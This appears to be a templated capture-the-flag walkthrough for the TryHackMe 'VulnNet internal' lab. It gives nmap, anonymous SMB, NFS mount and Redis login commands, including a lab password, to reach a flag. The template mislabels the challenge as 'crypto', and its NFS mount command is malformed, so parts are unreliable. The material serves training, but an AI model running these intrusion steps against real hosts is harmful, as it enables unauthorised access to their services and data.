# VulnNet internal

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-4859C1109D0AD321`
> Repository: Slowdeb/Tryhackme
> Original path: VulnNet internal.md
> Source: https://github.com/Slowdeb/Tryhackme/blob/807db1d1d877ac045e0523a5e2aa5c4c3f273452/VulnNet%20internal.md
> License: not stated
> Validation: unverified
> Verification: imported
> Category: crypto

**Category:** `crypto`
**Subcategory:** `general`
**Platform:** Unknown
**Difficulty:** easy

## Description

Public write-up for VulnNet internal.

## Concept

Reproduce the documented solution for VulnNet internal and recover the flag.

## Objective

Reproduce the documented solution for VulnNet internal and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- Documented command 1
- Documented command 2
- Documented command 3
- Documented command 4

## Tools

nmap, file, smbclient

## Phases

### analysis: Documented command 1

Run the documented command 1 and inspect its output.

```bash
nmap -sV -sC -p- vulnet.thm -oN nmap.txt

-sV  →  Probe open ports to determine service
-sC  →  Scan using the default set of scripts
-p-  →  Scan all ports
-oN  →  Save the ouput of the scan in a file
vulnet.thm → ip address of the room
```

### exploitation: Documented command 2

Run the documented command 2 and inspect its output.

```bash
smbclient -L //vulnet.thm/
```

### exploitation: Documented command 3

Run the documented command 3 and inspect its output.

```bash
smbclient //vulnet.thm/shares -u Anonymous

mget  →  to download files
```

### exploitation: Documented command 4

Run the documented command 4 and inspect its output.

**Expected:** showmount -e

### exploitation: Documented command 5

Run the documented command 5 and inspect its output.

**Expected:** mkdir /tmp/conf

mount -t nfs -o id_address_of_room:/opt/conf /tmp/vuln -o nolock

### exploitation: Documented command 6

Run the documented command 6 and inspect its output.

```bash
./redis-cli -h vulnet.thm

auth B65Hx562F@ggAZ@F

keys *

get “internal flag”

lrange “authlist” 0 -4
```

## Source

- Repository: `Slowdeb/Tryhackme`
- Path: `VulnNet internal.md`
- Commit: `807db1d1d877ac045e0523a5e2aa5c4c3f273452`
- URL: https://github.com/Slowdeb/Tryhackme/blob/807db1d1d877ac045e0523a5e2aa5c4c3f273452/VulnNet%20internal.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
